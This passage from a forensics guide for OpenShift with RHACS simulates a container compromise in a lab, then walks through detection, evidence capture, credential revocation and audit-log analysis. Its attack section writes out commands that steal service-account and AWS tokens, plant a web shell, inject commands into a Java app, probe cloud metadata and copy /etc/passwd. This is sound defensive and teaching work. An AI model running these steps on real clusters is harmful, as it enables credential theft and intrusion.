      LOCK=$(acs "https://$CENTRAL/v1/processbaselines/key?key.deploymentId=$DID&key.containerName=$c&key.clusterId=$CID&key.namespace=$NSV" \
        | jq -r '.userLockedTimestamp // .stackRoxLockedTimestamp // empty')
      if [[ -z "$LOCK" || "$NOW" < "$LOCK" ]]; then
        PENDING=$((PENDING + 1)); echo "  $d/$c: learning, locks at ${LOCK:-unknown}"
      else
        echo "  $d/$c: locked"
      fi
    done
  done
  [ $PENDING -eq 0 ] && { echo "All baselines locked. You can start section 4."; break; }
  echo "$(date +%T) $PENDING baseline(s) still learning; checking again in 5 minutes"; echo
  sleep 300
done
```

Example output while you wait, and at the end:

```
  victim-a/app: learning, locks at 2026-12-10T20:30:56.744508660Z
  victim-b/app: learning, locks at 2026-12-10T20:31:02.546138880Z
  ...
14:42:10 7 baseline(s) still learning; checking again in 5 minutes
...
  victim-f/app: locked
All baselines locked. You can start section 4.
```

> **Note:** The 1-hour wait is only needed because this test installs RHACS and deploys the workloads just before the attack. In production, enable baseline auto-lock when you set up RHACS (`autoLock` is `Disabled` by default), so established workloads already have locked baselines when an incident happens. Enabling it later doesn't lock baselines that already finished their observation period; lock those in **Risk → Process discovery**. A workload deployed less than an hour before an attack is still being observed and isn't covered yet.

## 3. Optional: test checkpointing before the incident

While you wait, check that checkpointing works and see what it costs. The commands below don't run anything inside the containers, so they don't affect the baselines.

```bash
POD=$(oc get pod -n $NSV -l app=victim-f -o jsonpath='{.items[0].metadata.name}')
NODE=$(oc get pod -n $NSV $POD -o jsonpath='{.spec.nodeName}')
checkpoint $NODE $NSV $POD app
```

Example output:

```
{"items":["/var/lib/kubelet/checkpoints/checkpoint-victim-f-..._forensics-victim-app-2026-11-24T00:10:44Z.tar"]}
HTTP 200 26.827187s
```

Measured results:

| Container | Result |
|---|---|
| Distroless (`victim-e`) | 200 in 0.3–0.5 s |
| Sidecar pod (`victim-c`) | Each container checkpointed separately, about 0.4 s each |
| 3 GiB (`victim-f`) | 26.8 s total, **frozen 5.3 s**, 3,076 MB archive on the node's root disk; the container **kept running** with 0 restarts |
| **Established TCP connection (`victim-a`)** | **HTTP 500**: `CRIU … Connected TCP socket, consider using --tcp-established option`. The kubelet API has no option for this. The workaround is in [step 6.5](#65-checkpoint-the-container). |

## 4. Simulate the attack

> **Stop:** only start this section after the wait loop in [section 2](#2-deploy-the-test-workloads) prints `All baselines locked`, about 1 hour after you deployed the workloads. If you start earlier, the attack's commands are learned as part of the baseline and [section 5](#5-detect-with-rhacs) shows no **Unauthorized Process Execution** violations. To recover, delete the victim deployments, re-run the deploy step in section 2 and wait again. New deployments start with fresh baselines.

### 4.1 Steal tokens from the node filesystem

This step simulates an attacker who has reached the node. Projected tokens are stored under the kubelet's pod directory:

```bash
POD=$(oc get pod -n $NSV -l app=victim-a -o jsonpath='{.items[0].metadata.name}')
NODE=$(oc get pod -n $NSV $POD -o jsonpath='{.spec.nodeName}')
UID_A=$(oc get pod -n $NSV $POD -o jsonpath='{.metadata.uid}')
C=$(collector_up $NODE)
oc exec -n forensics-tools $C -- sh -c "cat /host/var/lib/kubelet/pods/$UID_A/volumes/kubernetes.io~projected/kube-api-access-*/token" > sa.token
oc exec -n forensics-tools $C -- sh -c "cat /host/var/lib/kubelet/pods/$UID_A/volumes/kubernetes.io~projected/aws-token/token" > aws.token
chmod 600 *.token
```

When decoded, the service account token is **valid for 1 year** (`exp`), with `kubernetes.io.warnafter` set 1 hour after issue. It's bound to the pod and node. The AWS token (`aud: sts.amazonaws.com`) expires after 1 hour.

### 4.2 Use the stolen tokens from outside the cluster

```bash
curl -sk -H "Authorization: Bearer $(cat sa.token)" -H "User-Agent: attacker-curl/1.0" \
  "$API/api/v1/namespaces/forensics-victim/secrets/canary-secret" -o /dev/null -w '%{http_code}\n'   # 200
aws sts assume-role-with-web-identity --no-sign-request \
  --role-arn arn:aws:iam::${ACCOUNT}:role/${VICTIM_ROLE} --role-session-name stolen-token-test \
  --web-identity-token "$(cat aws.token)" > stolen-session.json
```

Repeat the first `curl` more than 1 hour after the token was issued. It still works, and the audit event now carries a `stale-token` annotation (see [section 7](#7-investigate-with-the-audit-log-and-cloudtrail)).

### 4.3 Attack inside the containers

```bash
# Reconnaissance and tampering: add an implant and a web shell, change one image file, delete another
oc exec -n $NSV $POD -- sh -c 'id; uname -r; ls -la /opt/app-root/'
oc exec -n $NSV $POD -- sh -c 'cp /usr/bin/curl /tmp/implant && chmod 755 /tmp/implant;
  printf "import os\nprint(os.popen(\"id\").read())\n" > /opt/app-root/src/shell.py;
  echo "# tampered-by-attacker" >> /opt/app-root/pyvenv.cfg; rm -f /opt/app-root/etc/generate_container_user'

# In-memory payload: the canary is ROT13-encoded in argv, so the plaintext exists only in memory
ENC=$(python3 -c "import codecs; print(codecs.encode('FORENSIC-CANARY-MEMORY-$RUNID','rot13'))")
oc exec -n $NSV $POD -- sh -c "nohup python -c \"import time,codecs; s=codecs.decode('$ENC','rot13'); time.sleep(10**7)\" >/dev/null 2>&1 &"

# Service account token use inside the pod
oc exec -n $NSV $POD -- sh -c 'T=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token);
  curl -sk -H "Authorization: Bearer $T" https://$KUBERNETES_SERVICE_HOST/api/v1/namespaces/forensics-victim/secrets -o /tmp/loot.json;
  curl -sk -H "Authorization: Bearer $T" https://$KUBERNETES_SERVICE_HOST/api/v1/secrets -o /dev/null'

# Tooling and failed attempts
oc exec -n $NSV $POD -- sh -c 'cp /usr/bin/true /tmp/kubectl && /tmp/kubectl get pods'
oc exec -n $NSV $POD -- sh -c '/tmp/does-not-exist; printf "echo hi\n" > /tmp/noexec.sh; chmod 644 /tmp/noexec.sh; /tmp/noexec.sh'

# Remote code execution against the Java app, including an IMDS probe
oc exec -n forensics-c2 deploy/c2-sim -- python -c "import urllib.request,urllib.parse; print(urllib.request.urlopen('http://victim-b.forensics-victim.svc:8080/run?cmd='+urllib.parse.quote('id; curl -s -m 3 http://169.254.169.254/latest/meta-data/ -o /dev/null -w imds=%{http_code}')).read().decode())"

# Data staged on a persistent volume
oc exec -n $NSV deploy/victim-d -- sh -c 'echo "exfil staging $(date -u)" > /data/stolen.txt; cp /etc/passwd /data/passwd.copy'
```

The IMDS probe returned `imds=000` (timeout). Pods on this ROSA HCP cluster couldn't reach EC2 instance metadata.

## 5. Detect with RHACS

Print the RHACS console URL and the `admin` password:

```bash
echo "URL:      https://$CENTRAL"
echo "Password: $ACS_PW"
```

Open the URL in a browser and log in with username `admin` and that password. The certificate is self-signed, so accept the browser warning. Then go to **Violations → User Workloads → Active**. The test namespaces are user workloads. **Platform** holds OpenShift and RHACS namespaces, **Nodes** holds node file-activity violations, and **All Violations** shows everything.

The list has one row per policy and affected entity, with its severity, lifecycle stage and time. This is your starting point: click a policy name to open that violation. The collector pods in `forensics-tools` also show up here, because your own responder activity triggers the same policies:

![Violations → User Workloads → Active: one row per policy and entity](images/violations-list.png)

Within about a minute (about 40 seconds in testing), RHACS raised the following, each with full process details (path, arguments, UID, parent process and time):
- **Unauthorized Process Execution**, for every new binary after the baseline locked
- **Kubernetes Actions: Exec into Pod**, including the full command text
- **Shell Spawned by Java Application**
- **Process Targeting Cluster Kubelet Endpoint** and **Process Targeting Kubernetes Service Endpoint**
- the custom token-path, `kubectl` and file-activity policies

The custom file-activity policy also fires on `victim-b` when it starts, before any attack, because the JVM creates `/tmp/hsperfdata_*`. Exclude that path if you reuse the policy.

Each violation opens to the same layout. Click a row in the violations list to open it, then read the **Violation events** on the **Violation** tab. The **Deployment** and **Policy** tabs show what was affected and which rule fired. The rest of this section walks through the violations worth opening.

### Unauthorized Process Execution (`victim-a`)

**To open it:** in **Violations → User Workloads**, click **Unauthorized Process Execution** in the `victim-a` row.

Each binary that ran outside the locked baseline is listed with its container ID, user ID, time and full arguments. This is the most complete record of what the attacker ran inside the container:

![Unauthorized Process Execution in victim-a: every binary outside the baseline, with arguments and UID](images/attacker-process-list.png)

### Process discovery (`victim-a`)

**To open it:** go to **Risk**, click `victim-a` in the **User Workloads** list, then open the **Process discovery** tab.

The **Event Timeline** at the top counts policy violations, process activities and restarts. **History of Running Processes** lists every binary the deployment has run; the ones outside the baseline are outlined in red with a warning icon. **Spec Container Baselines** at the bottom shows the locked baseline (`/opt/app-root/bin/python` only). The attacker's in-memory payload also ran as `python`, so it is not flagged:

![Process discovery for victim-a: processes outside the locked baseline are flagged in red](images/process-discovery.png)

### Shell Spawned by Java Application (`victim-b`)

**To open it:** in **Violations → User Workloads**, click **Shell Spawned by Java Application** in the `victim-b` row.

This is the remote code execution against the Java app. The arguments show the attacker's command, including the IMDS probe to `169.254.169.254`:

![Shell Spawned by Java Application in victim-b, including the IMDS probe in the arguments](images/java-sh-rce-lineage.png)

### Kubernetes Actions: Exec into Pod (`victim-a`)

**To open it:** in **Violations → User Workloads**, click **Kubernetes Actions: Exec into Pod** in the `victim-a` row.

One event per `oc exec`, with the full command text, the pod and container, and the user and groups that made the request. This is how you tie the activity to an identity. It also shows the failed attempts (`/tmp/does-not-exist`, `/tmp/noexec.sh`) that produce no process events:

![Exec into Pod in victim-a: full command text and the requesting user for each exec](images/exec-command-text.png)

### Custom policy: SA token path in process args (`victim-a`)

**To open it:** in **Violations → User Workloads**, click **FG: SA token path in process args** in the `victim-a` row. The screenshot was taken with an earlier name for the same policy.

The custom policy from [step 1.6](#16-add-detection-policies-for-this-scenario) caught the attacker reading the service account token and using it with `curl`:

![Custom policy: service account token read and used with curl in victim-a](images/token-theft-rule.png)

### Custom policy: file change in app writable paths (`victim-a`)

**To open it:** in **Violations → User Workloads**, click **FG: file change in app writable paths** in the `victim-a` row. The screenshot was taken with an earlier name for the same policy.

File Activity Monitoring reported the implant being created, its permission change to `0755`, and the web shell `shell.py`, each with the process that made the change:

![File activity in victim-a: implant created, permission changed, web shell created](images/fam-container.png)

### Node file activity

Node file activity is reported only for changes made by **host processes**, not by pods. To simulate an administrator's SSH session, run a transient systemd unit on the node:

```bash
C=$(collector_up $NODE)   # recreates the collector if it has exited
hostx $C 'systemd-run --wait --quiet sh -c "echo v1 > /etc/ft-canary.conf"'
sleep 60   # let the FAM host scan (every 30 s) pick up the inode
hostx $C 'systemd-run --wait --quiet sh -c "echo v2 >> /etc/ft-canary.conf; rm -f /etc/ft-canary.conf"'
```

**To open it:** go to **Violations → Nodes**, then click **FG: node canary file change** in the row for your node.

Each file operation on the canary is listed with the node's hostname, the path, and the process and UID that made the change (here `sh` running as root, UID 0). This is how you see changes an administrator or attacker made directly on the node:

![Violations → Nodes: FG: node canary file change, with the file operation, path and process](images/fam-node.png)

> **Important:** The same edits made from a privileged pod with `chroot /host` were **not** reported as node events. RHACS attributes them to the pod, so cover privileged pods with deployment-source file policies or process detection.

**What RHACS did not detect:**
- **Failed exec attempts** (`ENOENT` and `EACCES`) produce no process events. They appear only as text in the parent shell's arguments.
- **A process whose path is already in the baseline** isn't flagged. The in-memory payload ran as `python`, the same binary as the app.
- The default **Process Targeting Kubernetes Service Endpoint** policy matches only cluster-scoped API paths (such as `/api/v1/secrets`), **not namespaced paths** (`/api/v1/namespaces/<ns>/secrets`).
- RHACS stores process arguments, so **a bearer token passed on a command line ends up in the alert**. Restrict access to RHACS accordingly.

## 6. Respond and collect evidence

> **Don't delete the pod.** Don't let RHACS kill it either. Deleting the pod destroys the memory and the writable layer (see [section 8](#8-rhacs-enforcement-and-the-responder)).

### 6.1 Scope

```bash
oc get pods -A -o json | jq -r '.items[] | select(.spec.serviceAccountName=="victim-sa") | "\(.metadata.namespace)/\(.metadata.name) \(.spec.nodeName)"'
IMG=$(oc get pod -n $NSV $POD -o jsonpath='{.status.containerStatuses[0].imageID}')
oc get pods -A -o json | jq -r --arg i "$IMG" '.items[] | select([.status.containerStatuses[]?.imageID] | index($i)) | "\(.metadata.namespace)/\(.metadata.name)"'
```

Searching by image digest also returns pods that only share the same base image, so review the results.

### 6.2 Preserve the node

Cordoning a node doesn't stop ROSA from replacing it. Turn off AutoRepair on its machine pool:

```bash
rosa edit machinepool -c $CLUSTER --autorepair=false forensics
oc adm cordon $NODE
oc label node $NODE forensics/hold=true
```

### 6.3 Capture volatile state before isolating

```bash
C=$(collector_up $NODE)   # recreates the collector if it has exited
CID=$(oc get pod -n $NSV $POD -o jsonpath='{.status.containerStatuses[0].containerID}' | sed 's#cri-o://##')
PID=$(hostx $C "crictl inspect $CID | jq -r .info.pid")
hostx $C "crictl inspect $CID"        > evidence/crictl-inspect.json   # contains env-var secrets
hostx $C "pstree -aplnt $PID"         > evidence/pstree.txt
hostx $C "nsenter -t $PID -n ss -tanpie" > evidence/sockets.txt
oc exec -n forensics-tools $C -- sh -c "nsenter -t $PID -n timeout --preserve-status 20 tcpdump -i any -nn -w -" > evidence/pre-isolation.pcap
```

`pstree` showed the attacker's process (`python -c … rot13 …`) as a child of the app. `ss` showed `ESTAB … -> <c2-service-ip>:4444 users:(("python",…))`.

### 6.4 Isolate the pod

```bash
cat <<'EOF' | oc apply -f -
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata: {name: quarantine-deny-all, namespace: forensics-victim}
spec:
  podSelector: {matchLabels: {quarantine: "true"}}
  policyTypes: [Ingress, Egress]
EOF
oc label pod -n $NSV $POD quarantine=true app=victim-a-quarantined forensics/hold=true --overwrite
```

Changing the `app` label detaches the pod from its ReplicaSet, which starts a replacement. The app logged `c2 lost: timed out` within 25 seconds. **Kubelet liveness probes still pass under deny-all**: the quarantined pod ran for 30 minutes with 0 restarts. If an app's liveness check depends on a dependency that the isolation now blocks, checkpoint it first.

> **Tip:** After isolation, RHACS lists two entries for this workload under **Risk**: the Deployment `victim-a`, and the quarantined pod as a separate entity named after the pod itself. Run `echo $POD` to see that name; it has a different suffix in every run (for example `victim-a-67996bb77b-w76sf`). The pod entity has an empty history. The attack's process history and Event Timeline stay with the Deployment, so open **Risk → victim-a → Process discovery**.

### 6.5 Checkpoint the container

The kernel keeps the cut C2 socket in `ESTAB`, so the checkpoint still fails. Close the socket from the node (its state is already in `sockets.txt`), then checkpoint:

```bash
checkpoint $NODE $NSV $POD app                                   # HTTP 500: Connected TCP socket
hostx $C "nsenter -t $PID -n ss -K -tn '( dport = :4444 )'"      # close the C2 socket
checkpoint $NODE $NSV $POD app                                   # HTTP 200
```

Every checkpoint is recorded in the API audit log (`create nodes/proxy …/checkpoint/<ns>/<pod>/<container>`) and in the node's CRI-O journal (`Checkpointed container: <id>`).

### 6.6 Copy, verify and analyse the checkpoint

```bash
F=$(hostx $C "ls -t /var/lib/kubelet/checkpoints | grep victim-a | head -1")
hostx $C "sha256sum /var/lib/kubelet/checkpoints/$F"
oc exec -n forensics-tools $C -- cat /host/var/lib/kubelet/checkpoints/$F > evidence/$F   # binary-safe
shasum -a 256 evidence/$F                                                                 # must match

cd evidence && podman run --rm -e F=$F -e RUNID=$RUNID -v "$PWD":/evidence:Z localhost/forensics-analysis:1 sh -c '
  checkpointctl inspect "$F" --ps-tree-cmd --sockets --stats
  checkpointctl inspect "$F" --ps-tree-env | grep -E "CANARY|AWS_ROLE"
  # PID of the attacker process (its command line contains rot13), from the checkpoint process tree
  APID=$(checkpointctl inspect "$F" --ps-tree-cmd --format json | jq -r "[.[0].process_tree | .. | objects | select(.cmdline? // \"\" | test(\"rot13\"))][0].pid")
  echo "attacker PID: $APID"
  checkpointctl memparse "$F" --pid "$APID" --search "FORENSIC-CANARY-MEMORY-$RUNID"
  tar --force-local -tf "$F" | grep -E "rootfs-diff|deleted"'; cd ..
```

The checkpoint showed:
- the process tree, including the attacker's process and its command line
- open sockets (the C2 connection `CLOSE` after `ss -K`, and DNS)
- the environment, including the canary secret and the AWS role ARN
- the **plaintext in-memory canary**, found with `memparse` in the attacker process

The PID differs in every run (it was 402 and 12 in two tests), so it's taken from the checkpoint's process tree. In a real investigation, choose the process to search from the `--ps-tree-cmd` output.

> **Important:** The checkpoint's `rootfs-diff.tar` contains **added** files and a `deleted.files` list, but **not files modified from the image**. In this test, the tampered `pyvenv.cfg` was missing. Always collect the overlay `upperdir` as well (next step). Checkpoint filenames contain `:`, so use `tar --force-local`.

### 6.7 Collect the writable layer

```bash
MERGED=$(hostx $C "crictl inspect $CID | jq -r .info.runtimeSpec.root.path")
UPPER=$(hostx $C "findmnt -n -o OPTIONS --target $MERGED | tr ',' '\n' | grep ^upperdir= | cut -d= -f2")
hostx $C "cd $UPPER && find . -mindepth 1 \( -type f -o -type c \) -printf '%M %s %p\n'"
oc exec -n forensics-tools $C -- sh -c "cd /host$UPPER && tar -cf - --numeric-owner ." > evidence/upperdir.tar
```

The upper directory held the modified `pyvenv.cfg`, a whiteout (character device) for the deleted file, and every added file, including `/tmp/loot.json` (the stolen secrets).

### 6.8 Logs, objects and the image

```bash
oc logs -n $NSV $POD --timestamps > evidence/app.log
oc adm node-logs $NODE -u kubelet --since=-2h > evidence/kubelet.log
oc adm node-logs $NODE -u crio --since=-2h > evidence/crio.log
oc adm inspect ns/$NSV --dest-dir=evidence/inspect
oc get events -n $NSV -o json > evidence/events.json
skopeo copy --override-os linux --override-arch amd64 "docker://$IMG" oci-archive:evidence/image.oci.tar
```

### 6.9 Snapshot the persistent volume and analyse it in isolation

```bash
cat <<'EOF' | oc apply -f -
apiVersion: snapshot.storage.k8s.io/v1
kind: VolumeSnapshot
metadata: {name: victim-d-data-forensic, namespace: forensics-victim}
spec: {volumeSnapshotClassName: csi-aws-vsc, source: {persistentVolumeClaimName: victim-d-data}}
EOF
oc wait --for=jsonpath='{.status.readyToUse}'=true volumesnapshot/victim-d-data-forensic -n $NSV --timeout=10m
VSC=$(oc get volumesnapshot victim-d-data-forensic -n $NSV -o jsonpath='{.status.boundVolumeSnapshotContentName}')
# csi-aws-vsc uses deletionPolicy: Delete. Retain the evidence so deleting the victim namespace doesn't delete the EBS snapshot
oc patch volumesnapshotcontent $VSC --type merge -p '{"spec":{"deletionPolicy":"Retain"}}'
SNAPH=$(oc get volumesnapshotcontent $VSC -o jsonpath='{.status.snapshotHandle}')
echo "VSC=$VSC SNAPH=$SNAPH"
```

> **Important:** Without the patch, deleting the `victim-d-data-forensic` VolumeSnapshot or the `forensics-victim` namespace deletes the EBS snapshot, even though the imported copy below uses `Retain`. In testing, the snapshot was gone after the namespace was deleted.

A PVC can only restore from a snapshot in its own namespace. To analyse the evidence in a separate namespace, import the EBS snapshot statically. The restored files keep the source namespace's UID and SELinux MCS labels, so the reader must run as root with `spc_t`:

```bash
cat <<EOF | oc apply -f -
apiVersion: v1
kind: Namespace
metadata:
  name: forensics-analysis
  labels: {security.openshift.io/scc.podSecurityLabelSync: "false", pod-security.kubernetes.io/enforce: privileged,
           pod-security.kubernetes.io/warn: privileged, pod-security.kubernetes.io/audit: privileged}
---
apiVersion: snapshot.storage.k8s.io/v1
kind: VolumeSnapshotContent
metadata: {name: victim-d-evidence-import}
spec:
  deletionPolicy: Retain
  driver: ebs.csi.aws.com
  source: {snapshotHandle: $SNAPH}
  volumeSnapshotClassName: csi-aws-vsc
  volumeSnapshotRef: {name: victim-d-evidence, namespace: forensics-analysis}
---
apiVersion: snapshot.storage.k8s.io/v1
kind: VolumeSnapshot
metadata: {name: victim-d-evidence, namespace: forensics-analysis}
spec: {volumeSnapshotClassName: csi-aws-vsc, source: {volumeSnapshotContentName: victim-d-evidence-import}}
---
apiVersion: v1
kind: PersistentVolumeClaim
metadata: {name: victim-d-evidence, namespace: forensics-analysis}
spec:
  storageClassName: gp3-csi
  accessModes: [ReadWriteOnce]
  resources: {requests: {storage: 1Gi}}
  dataSource: {apiGroup: snapshot.storage.k8s.io, kind: VolumeSnapshot, name: victim-d-evidence}
---
apiVersion: v1
kind: Pod
metadata: {name: evidence-reader, namespace: forensics-analysis}
spec:
  securityContext: {runAsUser: 0, seLinuxOptions: {type: spc_t}}
  containers:
  - {name: r, image: $MIN, command: ["sleep", "3600"], volumeMounts: [{name: ev, mountPath: /evidence, readOnly: true}]}
  volumes: [{name: ev, persistentVolumeClaim: {claimName: victim-d-evidence, readOnly: true}}]
EOF
oc wait --for=condition=Ready pod/evidence-reader -n forensics-analysis --timeout=5m
oc exec -n forensics-analysis evidence-reader -- sh -c 'ls -la /evidence; cat /evidence/stolen.txt'
```

A snapshot of the worker's root volume (`aws ec2 create-snapshot`) also works. A 300 GB volume was still `pending` after 30 minutes, though, so start it early. Agree whole-node evidence collection with Red Hat Support.

### 6.10 Revoke the stolen credentials

```bash
# Kubernetes: recreating the ServiceAccount invalidates every token bound to it
oc delete sa victim-sa -n $NSV && oc create sa victim-sa -n $NSV
curl -sk -H "Authorization: Bearer $(cat sa.token)" "$API/api/v1/namespaces/$NSV/secrets" -o /dev/null -w '%{http_code}\n'   # 401

# AWS, step 1: block new sessions. STS validates the stolen web-identity token against the OIDC keys, not the
# ServiceAccount, so it can still assume the role until it expires (up to 1 hour). This also blocks the real workload.
cat > victim-role-trust-blocked.json <<EOF
{"Version":"2012-10-17","Statement":[
 {"Effect":"Allow","Principal":{"Federated":"arn:aws:iam::${ACCOUNT}:oidc-provider/${OIDC}"},
  "Action":"sts:AssumeRoleWithWebIdentity",
  "Condition":{"StringEquals":{"${OIDC}:sub":"system:serviceaccount:forensics-victim:victim-sa","${OIDC}:aud":"sts.amazonaws.com"}}},
 {"Effect":"Deny","Principal":{"Federated":"arn:aws:iam::${ACCOUNT}:oidc-provider/${OIDC}"},
  "Action":"sts:AssumeRoleWithWebIdentity"}]}
EOF
aws iam update-assume-role-policy --role-name ${VICTIM_ROLE} --policy-document file://victim-role-trust-blocked.json

# AWS, step 2: revoke sessions that were already issued
NOW=$(date -u +%FT%TZ)
aws iam put-role-policy --role-name ${VICTIM_ROLE} --policy-name AWSRevokeOlderSessions \
  --policy-document "{\"Version\":\"2012-10-17\",\"Statement\":[{\"Effect\":\"Deny\",\"Action\":[\"*\"],\"Resource\":[\"*\"],\"Condition\":{\"DateLessThan\":{\"aws:TokenIssueTime\":\"$NOW\"}}}]}"

# Check: the stolen token can no longer get a session (expect AccessDenied). IAM changes can take a few seconds to apply.
aws sts assume-role-with-web-identity --no-sign-request \
  --role-arn arn:aws:iam::${ACCOUNT}:role/${VICTIM_ROLE} --role-session-name stolen-after-revoke \
  --web-identity-token "$(cat aws.token)" --query AssumedRoleUser.Arn --output text
```

Restore the original trust policy (`victim-role-trust.json`) only after the stolen token has expired and the workload has been rebuilt. Revoking sessions alone isn't enough: in testing, the stolen token obtained a new session after `AWSRevokeOlderSessions` was applied.

Recreating the ServiceAccount also removes its generated image-pull secret. Pods referencing it log `FailedToRetrieveImagePullSecret` until the secret is regenerated.

### 6.11 Store the evidence with integrity

```bash
# Hash and upload every evidence file, including the oc adm inspect directory
find evidence -type f -print0 | while IFS= read -r -d '' f; do
  h=$(shasum -a 256 "$f" | cut -d' ' -f1); echo "$(date -u +%FT%TZ),$(whoami),$f,$h" >> custody.csv
  aws s3 cp "$f" "s3://$BUCKET/$f" --metadata sha256=$h --only-show-errors
done
aws s3 cp custody.csv "s3://$BUCKET/custody.csv" --only-show-errors
aws s3 ls "s3://$BUCKET/evidence/" --recursive | wc -l    # should equal: find evidence -type f | wc -l

# Then remove checkpoint archives from every forensics node (including the step 3 tests); they contain memory and secrets
for n in $(oc get nodes -l purpose=forensics -o jsonpath='{.items[*].metadata.name}'); do
  CN=$(collector_up $n)
  oc exec -n forensics-tools $CN -- find /host/var/lib/kubelet/checkpoints -maxdepth 1 -type f -name 'checkpoint-*.tar' -print -delete
done
```

Attempting to delete a locked object version is refused with *"Access Denied because object protected by object lock"*.

## 7. Investigate with the audit log and CloudTrail

```bash
# Query the forwarded audit log; print one compact line per event
audit(){ aws logs filter-log-events --log-group-name ctllogfwd-$CLUSTER --filter-pattern "$1" \
  --query 'events[].message' --output json | jq -r '.[]' | jq -c "$2"; }
# Every use of the stolen service account token
audit '{ $.user.username = "system:serviceaccount:forensics-victim:victim-sa" && $.objectRef.resource = "secrets" }' \
  '{ts: .requestReceivedTimestamp, verb, code: .responseStatus.code, ua: .userAgent, src: .sourceIPs,
    jti: .user.extra["authentication.kubernetes.io/credential-id"], pod: .user.extra["authentication.kubernetes.io/pod-name"],
    stale: .annotations["authentication.k8s.io/stale-token"]}'
# Exec requests; the command is URL-encoded in uri
audit '{ $.objectRef.subresource = "exec" && $.objectRef.namespace = "forensics-victim" && $.stage = "ResponseComplete" }' \
  '{ts: .requestReceivedTimestamp, user: .user.username, pod: .objectRef.name, uri: .requestURI}'
# Responder checkpoint calls
audit '{ $.objectRef.resource = "nodes" && $.objectRef.subresource = "proxy" && $.stage = "ResponseComplete" }' \
  'select(.requestURI | contains("/checkpoint/")) | {ts: .requestReceivedTimestamp, user: .user.username, code: .responseStatus.code, uri: .requestURI}'
# Who deleted pods in the victim namespace
audit '{ $.objectRef.resource = "pods" && $.objectRef.namespace = "forensics-victim" && $.verb = "delete" && $.stage = "ResponseComplete" }' \
  '{ts: .requestReceivedTimestamp, user: .user.username, pod: .objectRef.name, code: .responseStatus.code}'
# AWS role misuse
aws cloudtrail lookup-events --lookup-attributes AttributeKey=ResourceName,AttributeValue=arn:aws:iam::${ACCOUNT}:role/${VICTIM_ROLE} \
  --query 'Events[].CloudTrailEvent' --output json | jq -r '.[]' | jq -c \
  '{time: .eventTime, event: .eventName, src: .sourceIPAddress, ua: .userAgent[:30], err: .errorCode}'
```

What the logs showed:
- **Each request made with a stolen bound token identifies that exact token and its origin.** `user.extra` carries `credential-id: JTI=…`, plus `pod-name`, `pod-uid` and `node-name`.
- **Reuse more than 1 hour after issue is flagged**: `authentication.k8s.io/stale-token: "subject: system:serviceaccount:forensics-victim:victim-sa, seconds after warning threshold: 73"`.
- **`sourceIPs` is an internal hosted-control-plane address for every caller**, including requests from outside the cluster. **You can't detect off-cluster token use by IP on ROSA HCP.** Use the JTI, the stale-token annotation and behaviour instead.
- **CloudTrail records the real public source IP** for `AssumeRoleWithWebIdentity`, including assumptions made with the stolen token from outside the cluster. Off-cluster misuse of a workload IAM role *can* be detected by IP. (The test role has no permissions, so the stolen session made no other AWS calls.)
- A pod killed by RHACS shows as `delete pods by system:serviceaccount:stackrox:sensor`.

Merged into one UTC timeline, these sources reproduced every attack and response step within seconds.

## 8. RHACS enforcement and the responder

Sections 1 to 7 use inform-only policies on purpose: RHACS detects and alerts, and you respond without destroying evidence. This section turns enforcement on to show what it does to an investigation. Strong enforcement can stop an attack, but it can also be switched off, block your own responders, or destroy the evidence you need, so decide your enforcement settings before an incident. Run this section after you've collected the evidence.

### 8.1 Block exec inline

A runtime policy on `Kubernetes Resource = PODS_EXEC` with `FAIL_KUBE_REQUEST_ENFORCEMENT` blocks `oc exec` at the API server, and RHACS records each blocked request as an **Attempted** violation. Create the policy, scoped to the victim namespace:

```bash
POLICY_ID=$(jq -n '{name:"FG: block exec in forensics-victim", description:"forensics guide", rationale:"forensics guide", remediation:"n/a",
  categories:["Anomalous Activity"], lifecycleStages:["RUNTIME"], eventSource:"DEPLOYMENT_EVENT", severity:"HIGH_SEVERITY",
  scope:[{namespace:"forensics-victim"}],
  policySections:[{sectionName:"rule", policyGroups:[{fieldName:"Kubernetes Resource", values:[{value:"PODS_EXEC"}]}]}],
  enforcementActions:["FAIL_KUBE_REQUEST_ENFORCEMENT"], disabled:false}' \
  | acs -X POST "https://$CENTRAL/v1/policies?enableStrictValidation=true" -H 'Content-Type: application/json' -d @- | jq -r '.id // .message')
echo $POLICY_ID
```

Wait about 30 seconds for the policy to reach the admission controller, then try an exec:

```bash
oc exec -n $NSV deploy/victim-b -- id
```

```
Error from server (Failed currently enforced policies from RHACS): admission webhook "k8sevents.stackrox.io" denied the request:
The attempted operation violated one or more enforced policies, described below:

Policy: FG: block exec in forensics-victim
...
```

The message also lists the built-in **Kubernetes Actions: Exec into Pod** policy. It matched the same request but only alerts. Open the violation under **Violations → User Workloads**, or print a direct link:

```bash
acs "https://$CENTRAL/v1/alerts?query=Violation%20State%3AAttempted" \
  | jq -r --arg c "$CENTRAL" '.alerts[] | "\(.policy.name) | \(.deployment.name) | https://\($c)/main/violations/\(.id)"'
```

**To open it in the console:** go to **Violations → User Workloads**, open the **Attempted** tab, then click **FG: block exec in forensics-victim** in the `victim-b` row.

The state is **Attempted**, which means RHACS blocked the request instead of just alerting. Each event shows the blocked command, the pod and container, and the user and groups that tried it. The **Enforcement** tab confirms the action RHACS took:

![Violations → User Workloads → Attempted: the blocked exec, with the command and requesting user](images/blocked-exec-inline.png)

The policy blocks every `oc exec` into the namespace, including your own, so remove it after the test:

```bash
acs -X DELETE "https://$CENTRAL/v1/policies/$POLICY_ID"
```

### 8.2 Other enforcement results

The remaining checks were one-off tests that disrupt the cluster, so they aren't scripted here.

| Check | Result | What to do |
|---|---|---|
| **Enforcement fails open** | The admission webhooks use `failurePolicy: Ignore` (12 s timeout). With `admission-control` scaled to 0 replicas, exec was allowed, the operator didn't restore the replicas within a minute, and Central still reported `HEALTHY`. | Alert on changes to `deployments/scale` in the `stackrox` namespace. |
| **Enforcement can block responders** | With an exec/attach policy and a deploy-time privileged-container policy enforced in the forensics namespace, `oc debug node` and `oc exec` into the collector pod were both denied. The checkpoint call (`nodes/proxy`) is never intercepted. | Exclude the forensics namespace from these policies, or keep pre-built collector manifests with the `admission.stackrox.io/break-glass` annotation. It bypasses deploy-time enforcement and is logged, but `oc debug` can't add it. |
| **Kill-pod destroys evidence** | With `KILL_POD_ENFORCEMENT` on unexpected processes, the attacker's exec was killed (exit 137) within about 1 second. The pod was deleted and replaced, and its writable layer disappeared from the node, so a checkpoint was impossible. Only the RHACS alert remains, under **Resolved**. | For workloads you might need to investigate, isolate and checkpoint them (steps 6.4 and 6.5) instead of killing the pod. |
